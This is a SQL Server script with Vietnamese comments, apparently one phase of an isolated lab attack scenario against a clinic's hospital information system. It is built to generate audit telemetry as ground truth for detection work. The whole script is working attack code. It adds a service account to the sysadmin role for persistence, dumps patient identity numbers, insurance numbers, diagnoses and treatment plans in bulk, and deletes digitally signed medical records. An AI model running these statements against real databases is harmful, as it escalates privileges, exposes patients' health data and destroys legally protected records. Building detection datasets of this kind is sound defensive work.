-- abuse_svc_his_read_delete_emr.sql - Kich ban 3, pha P2 (persistence) + P4 (doc hang loat + xoa benh an).
-- Lab co lap. MITRE: T1078/T1098, T1005, T1485.
-- Thu tu chay: enable_xp_cmdshell (P3) -> file nay (P2+P4) -> disable_sql_audit (P5)
-- Phai doc/xoa khi audit con ON moi sinh 33205 lam ground truth.  tat audit truoc thi DELETE khong con dau vet de bat.
-- Tien de: phien da o quyen sysadmin (lay o P2 qua single-user mode, xem README.md).
-- Telemetry sinh ra (audit con ON): 33205 role-change, 33205 SELECT sl lon, 33205 DELETE ho so da ky (vuot DENY, vi pham TT13).

SELECT SYSDATETIME() AS P2_P4_BatDau;
GO

-- P2 (persistence): tu nang SVC_HIS_Database len sysadmin -> sinh 33205 SERVER_ROLE_MEMBER_CHANGE (moc V4 bat), bypass DENY DELETE.
ALTER SERVER ROLE [sysadmin] ADD MEMBER [CLINIC\SVC_HIS_Database];   -- chi chay duoc sau khi qua single-user mode
GO

-- P4a: doc hang loat (T1005) -> dump toan bo bang, sinh 33205 SELECT lon, khac han SELECT le cua nhieu nen.
SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen, ChanDoanICD10, PhacDoDieuTri
FROM HIS_ClinicDB.dbo.HoSoBenhAn;
GO

-- P4b: xoa benh an da ky so (T1485) -> TT13 cam tuyet doi, sinh 33205 DELETE tren DaKySoTT13 = 1.
DELETE FROM HIS_ClinicDB.dbo.HoSoBenhAn
WHERE DaKySoTT13 = 1;
GO

SELECT SYSDATETIME() AS P2_P4_KetThuc;
GO